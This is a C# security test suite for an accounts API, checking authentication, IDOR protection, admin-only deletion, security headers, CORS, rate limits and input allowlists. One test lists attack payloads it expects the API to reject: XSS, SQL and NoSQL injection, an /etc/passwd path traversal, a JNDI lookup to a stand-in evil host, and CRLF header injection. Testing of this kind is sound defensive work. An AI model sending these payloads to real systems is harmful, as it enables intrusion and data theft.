using System.Net;
using System.Net.Http.Json;
using System.Text.Json;
using Pragma.Accounts.Domain.Model.Exceptions;
using Pragma.Accounts.Infrastructure.Api;

namespace Pragma.Accounts.Tests.Api;

/// <summary>Authentication (deny by default), object-level authorization (IDOR), App Role policy and input allowlists.</summary>
public sealed class SecurityApiTests(AccountsApiFactory factory) : IClassFixture<AccountsApiFactory>
{
    private const string Base = AccountEndpoints.BasePath;
    private readonly CancellationToken _ct = TestContext.Current.CancellationToken;

    private static AccountRequest NewAccount() => new("Ana Perez", "ana.perez@example.com", "SAVINGS", 100m);

    private async Task<(string Id, string ETag)> CreateAsAsync(HttpClient client)
    {
        var response = await client.PostAsJsonAsync(Base, NewAccount(), _ct);
        response.EnsureSuccessStatusCode();
        return ((await response.Content.ReadFromJsonAsync<AccountResponse>(_ct))!.Id, response.Headers.ETag!.ToString());
    }

    [Theory]
    [InlineData("GET", "/api/v1/accounts")]
    [InlineData("GET", "/api/v1/accounts/acc-1")]
    [InlineData("POST", "/api/v1/accounts")]
    [InlineData("PUT", "/api/v1/accounts/acc-1")]
    [InlineData("PATCH", "/api/v1/accounts/acc-1")]
    [InlineData("DELETE", "/api/v1/accounts/acc-1")]
    [InlineData("QUERY", "/api/v1/accounts/search")]
    [InlineData("GET", "/api/v1/accounts/events")]
    [InlineData("GET", "/api/v1/accounts/acc-1/credit-score")]
    public async Task EveryBusinessEndpoint_WithoutToken_Returns401Problem(string method, string path)
    {
        using var anonymous = factory.CreateClient();
        using var request = new HttpRequestMessage(new HttpMethod(method), path);

        var response = await anonymous.SendAsync(request, _ct);

        Assert.Equal(HttpStatusCode.Unauthorized, response.StatusCode);
        using var problem = JsonDocument.Parse(await response.Content.ReadAsStringAsync(_ct));
        Assert.Equal(ErrorCatalog.Unauthorized.Code, problem.RootElement.GetProperty("code").GetString());
    }

    [Theory]
    [InlineData("/health/live")]
    [InlineData("/health/ready")]
    [InlineData("/openapi/v1.json")]
    public async Task PlatformEndpoints_AreAnonymous(string path)
    {
        using var anonymous = factory.CreateClient();

        Assert.Equal(HttpStatusCode.OK, (await anonymous.GetAsync(path, _ct)).StatusCode);
    }

    [Fact]
    public async Task Create_RecordsTheCallerAsOwner_AndListShowsOnlyTheirAccounts()
    {
        var alice = factory.ClientFor("alice");
        var bob = factory.ClientFor("bob");
        var (aliceId, _) = await CreateAsAsync(alice);
        var (bobId, _) = await CreateAsAsync(bob);

        var aliceList = await alice.GetFromJsonAsync<AccountPage>($"{Base}?limit=100", _ct);
        var bobList = await bob.GetFromJsonAsync<AccountPage>($"{Base}?limit=100", _ct);
        var adminList = await factory.AdminClient().GetFromJsonAsync<AccountPage>($"{Base}?limit=100", _ct);

        Assert.Equal([aliceId], aliceList!.Items.Select(a => a.Id));
        Assert.Equal([bobId], bobList!.Items.Select(a => a.Id));
        Assert.Contains(adminList!.Items, a => a.Id == aliceId);
        Assert.Contains(adminList.Items, a => a.Id == bobId);
    }

    [Fact]
    public async Task Idor_AnotherUsersAccount_LooksLikeItDoesNotExist_ForEveryOperation()
    {
        var (id, etag) = await CreateAsAsync(factory.ClientFor("victim"));
        var attacker = factory.ClientFor("attacker");
        using var put = new HttpRequestMessage(HttpMethod.Put, $"{Base}/{id}") { Content = JsonContent.Create(NewAccount()) }.WithIfMatch(etag);
        using var patch = new HttpRequestMessage(HttpMethod.Patch, $"{Base}/{id}") { Content = JsonContent.Create(new AccountPatchRequest(null, null, null, 1m, null)) }.WithIfMatch(etag);

        Assert.Equal(HttpStatusCode.NotFound, (await attacker.GetAsync($"{Base}/{id}", _ct)).StatusCode);
        Assert.Equal(HttpStatusCode.NotFound, (await attacker.SendAsync(put, _ct)).StatusCode);
        Assert.Equal(HttpStatusCode.NotFound, (await attacker.SendAsync(patch, _ct)).StatusCode);
        Assert.Equal(HttpStatusCode.NotFound, (await attacker.GetAsync($"{Base}/{id}/credit-score", _ct)).StatusCode);

        // The victim still sees the untouched account.
        var intact = await factory.ClientFor("victim").GetFromJsonAsync<AccountResponse>($"{Base}/{id}", _ct);
        Assert.Equal(100m, intact!.Balance);
    }

    [Fact]
    public async Task Idor_ExistingAndMissingIdsAreIndistinguishable()
    {
        var (id, _) = await CreateAsAsync(factory.ClientFor("victim"));
        var attacker = factory.ClientFor("attacker");

        var foreign = await attacker.GetAsync($"{Base}/{id}", _ct);
        var missing = await attacker.GetAsync($"{Base}/00000000-0000-7000-8000-000000000000", _ct);

        Assert.Equal(foreign.StatusCode, missing.StatusCode);
        using var foreignProblem = JsonDocument.Parse(await foreign.Content.ReadAsStringAsync(_ct));
        using var missingProblem = JsonDocument.Parse(await missing.Content.ReadAsStringAsync(_ct));
        Assert.Equal(missingProblem.RootElement.GetProperty("title").GetString(), foreignProblem.RootElement.GetProperty("title").GetString());
    }

    [Fact]
    public async Task Admin_CanReadAnotherUsersAccount()
    {
        var (id, _) = await CreateAsAsync(factory.ClientFor("someone"));

        Assert.Equal(HttpStatusCode.OK, (await factory.AdminClient().GetAsync($"{Base}/{id}", _ct)).StatusCode);
    }

    [Fact]
    public async Task Delete_WithoutTheAdminRole_Returns403_EvenForTheOwner()
    {
        var owner = factory.ClientFor("an-owner");
        var (id, _) = await CreateAsAsync(owner);

        var response = await owner.DeleteAsync($"{Base}/{id}", _ct);

        Assert.Equal(HttpStatusCode.Forbidden, response.StatusCode);
        using var problem = JsonDocument.Parse(await response.Content.ReadAsStringAsync(_ct));
        Assert.Equal(ErrorCatalog.Forbidden.Code, problem.RootElement.GetProperty("code").GetString());
        Assert.Equal(HttpStatusCode.OK, (await owner.GetAsync($"{Base}/{id}", _ct)).StatusCode);
    }

    [Fact]
    public async Task Delete_WithAnUnrelatedRole_Returns403()
    {
        var (id, _) = await CreateAsAsync(factory.OwnerClient());
        var reader = factory.ClientFor("reader-1", "Accounts.Reader");

        Assert.Equal(HttpStatusCode.Forbidden, (await reader.DeleteAsync($"{Base}/{id}", _ct)).StatusCode);
    }

    [Theory]
    [InlineData("<script>alert(1)</script>")]
    [InlineData("<img src=x onerror=alert(1)>")]
    [InlineData("Robert'); DROP TABLE accounts;--")]
    [InlineData("' OR '1'='1")]
    [InlineData("{\"$ne\": null}")]
    [InlineData("../../etc/passwd")]
    [InlineData("${jndi:ldap://evil/a}")]
    [InlineData("Ana\r\nX-Injected: 1")]
    [InlineData("1234567890")]
    public async Task HolderName_WithMaliciousPayload_IsRejectedBeforeReachingTheDomain(string payload)
    {
        var response = await factory.OwnerClient().PostAsJsonAsync(Base, NewAccount() with { HolderName = payload }, _ct);

        Assert.Equal(HttpStatusCode.BadRequest, response.StatusCode);
        using var problem = JsonDocument.Parse(await response.Content.ReadAsStringAsync(_ct));
        Assert.True(problem.RootElement.GetProperty("errors").TryGetProperty("holderName", out _));
    }

    [Theory]
    [InlineData("savings")]
    [InlineData("SAVINGS; DROP")]
    [InlineData("<b>")]
    [InlineData("AB")]
    public async Task AccountType_OutsideTheAllowlist_IsRejected(string payload)
    {
        var response = await factory.OwnerClient().PostAsJsonAsync(Base, NewAccount() with { AccountType = payload }, _ct);

        Assert.Equal(HttpStatusCode.BadRequest, response.StatusCode);
    }

    [Fact]
    public async Task Responses_IncludeEverySecurityHeader_AndNoServerHeader()
    {
        var response = await factory.OwnerClient().GetAsync($"{Base}?limit=1", _ct);

        Assert.Equal("max-age=31536000; includeSubDomains", response.Headers.GetValues("Strict-Transport-Security").Single());
        Assert.Equal("nosniff", response.Headers.GetValues("X-Content-Type-Options").Single());
        Assert.Equal("DENY", response.Headers.GetValues("X-Frame-Options").Single());
        Assert.Equal("no-referrer", response.Headers.GetValues("Referrer-Policy").Single());
        Assert.Equal("default-src 'none'; frame-ancestors 'none'", response.Headers.GetValues("Content-Security-Policy").Single());
        Assert.Equal("no-store", response.Headers.GetValues("Cache-Control").Single());
        Assert.False(response.Headers.Contains("Server"));
    }

    [Fact]
    public async Task ErrorResponses_AlsoIncludeSecurityHeaders()
    {
        using var anonymous = factory.CreateClient();

        var response = await anonymous.GetAsync($"{Base}/x", _ct);

        Assert.True(response.Headers.Contains("Strict-Transport-Security"));
        Assert.True(response.Headers.Contains("Content-Security-Policy"));
    }

    [Fact]
    public async Task Cors_Preflight_FromAnAllowedOrigin_IsAnsweredWithoutAuthentication()
    {
        using var anonymous = factory.CreateClient();
        using var request = new HttpRequestMessage(HttpMethod.Options, Base)
            .WithHeader("Origin", "https://app.example.test")
            .WithHeader("Access-Control-Request-Method", "POST")
            .WithHeader("Access-Control-Request-Headers", "authorization,content-type,idempotency-key,if-match");

        var response = await anonymous.SendAsync(request, _ct);

        Assert.Equal(HttpStatusCode.NoContent, response.StatusCode);
        Assert.Equal("https://app.example.test", response.Headers.GetValues("Access-Control-Allow-Origin").Single());
        Assert.Contains("POST", string.Join(',', response.Headers.GetValues("Access-Control-Allow-Methods")), StringComparison.Ordinal);
        Assert.Contains("Idempotency-Key", string.Join(',', response.Headers.GetValues("Access-Control-Allow-Headers")), StringComparison.OrdinalIgnoreCase);
    }

    [Fact]
    public async Task Cors_FromAnUnlistedOrigin_GetsNoCorsHeaders_AndNeverAWildcard()
    {
        using var anonymous = factory.CreateClient();
        using var preflight = new HttpRequestMessage(HttpMethod.Options, Base)
            .WithHeader("Origin", "https://evil.example")
            .WithHeader("Access-Control-Request-Method", "GET");
        using var actual = new HttpRequestMessage(HttpMethod.Get, $"{Base}?limit=1")
            .WithHeader("Origin", "https://evil.example")
            .WithHeader(TestAuthHandler.UserHeader, "owner-1");

        var preflightResponse = await anonymous.SendAsync(preflight, _ct);
        var actualResponse = await anonymous.SendAsync(actual, _ct);

        Assert.False(preflightResponse.Headers.Contains("Access-Control-Allow-Origin"));
        Assert.False(actualResponse.Headers.Contains("Access-Control-Allow-Origin"));
    }

    [Fact]
    public async Task Cors_AllowedOrigin_ExposesTheConcurrencyAndIdempotencyHeaders()
    {
        using var request = new HttpRequestMessage(HttpMethod.Get, $"{Base}?limit=1")
            .WithHeader("Origin", "https://app.example.test")
            .WithHeader(TestAuthHandler.UserHeader, "owner-1");
        using var anonymous = factory.CreateClient();

        var response = await anonymous.SendAsync(request, _ct);

        Assert.Equal("https://app.example.test", response.Headers.GetValues("Access-Control-Allow-Origin").Single());
        var exposed = string.Join(',', response.Headers.GetValues("Access-Control-Expose-Headers"));
        Assert.Contains("ETag", exposed, StringComparison.Ordinal);
        Assert.Contains("Location", exposed, StringComparison.Ordinal);
    }

    [Fact]
    public async Task Account_IsNeverReturnedWithItsRawEmail()
    {
        var (id, _) = await CreateAsAsync(factory.OwnerClient());

        var raw = await factory.OwnerClient().GetStringAsync($"{Base}/{id}", _ct);

        Assert.DoesNotContain("ana.perez@example.com", raw, StringComparison.Ordinal);
        Assert.DoesNotContain("ownerId", raw, StringComparison.OrdinalIgnoreCase);
    }
}

/// <summary>Native rate limiting: a client over its quota gets 429 with Retry-After and an RFC 7807 body.</summary>
public sealed class RateLimitedApiFactory : AccountsApiFactory
{
    protected override Dictionary<string, string?> Settings
    {
        get
        {
            var settings = base.Settings;
            settings["RateLimiting:PermitLimit"] = "3";
            settings["RateLimiting:WindowSeconds"] = "60";
            return settings;
        }
    }
}

public sealed class RateLimitTests(RateLimitedApiFactory factory) : IClassFixture<RateLimitedApiFactory>
{
    private readonly CancellationToken _ct = TestContext.Current.CancellationToken;

    [Fact]
    public async Task ExceedingThePermitLimit_Returns429WithRetryAfterAndProblemBody()
    {
        var client = factory.OwnerClient();
        var statuses = new List<HttpStatusCode>();
        HttpResponseMessage? rejected = null;
        for (var i = 0; i < 5; i++)
        {
            var response = await client.GetAsync($"{AccountEndpoints.BasePath}?limit=1", _ct);
            statuses.Add(response.StatusCode);
            if (response.StatusCode == HttpStatusCode.TooManyRequests)
            {
                rejected = response;
                break;
            }
        }

        Assert.Equal([HttpStatusCode.OK, HttpStatusCode.OK, HttpStatusCode.OK, HttpStatusCode.TooManyRequests], statuses);
        Assert.NotNull(rejected);
        Assert.True(rejected.Headers.Contains("Retry-After"));
        using var problem = JsonDocument.Parse(await rejected.Content.ReadAsStringAsync(_ct));
        Assert.Equal(ErrorCatalog.TooManyRequests.Code, problem.RootElement.GetProperty("code").GetString());
        Assert.Equal(429, problem.RootElement.GetProperty("status").GetInt32());
    }

    [Fact]
    public async Task HealthEndpoints_AreNeverRateLimited()
    {
        using var anonymous = factory.CreateClient();
        for (var i = 0; i < 10; i++)
        {
            Assert.Equal(HttpStatusCode.OK, (await anonymous.GetAsync("/health/live", _ct)).StatusCode);
        }
    }
}

public sealed class StreamLimitedApiFactory : AccountsApiFactory
{
    protected override Dictionary<string, string?> Settings
    {
        get
        {
            var settings = base.Settings;
            settings["RateLimiting:StreamConcurrency"] = "1";
            return settings;
        }
    }
}

public sealed class StreamConcurrencyTests(StreamLimitedApiFactory factory) : IClassFixture<StreamLimitedApiFactory>
{
    private readonly CancellationToken _ct = TestContext.Current.CancellationToken;

    [Fact]
    public async Task OnlyTheConfiguredNumberOfSseConnectionsIsAllowedPerClient()
    {
        var client = factory.OwnerClient();
        using var cts = CancellationTokenSource.CreateLinkedTokenSource(_ct);
        cts.CancelAfter(TimeSpan.FromSeconds(20));
        using var first = await client.GetAsync($"{AccountEndpoints.BasePath}/events", HttpCompletionOption.ResponseHeadersRead, cts.Token);

        using var second = await client.GetAsync($"{AccountEndpoints.BasePath}/events", HttpCompletionOption.ResponseHeadersRead, cts.Token);

        Assert.Equal(HttpStatusCode.OK, first.StatusCode);
        Assert.Equal(HttpStatusCode.TooManyRequests, second.StatusCode);
        await cts.CancelAsync();
    }
}
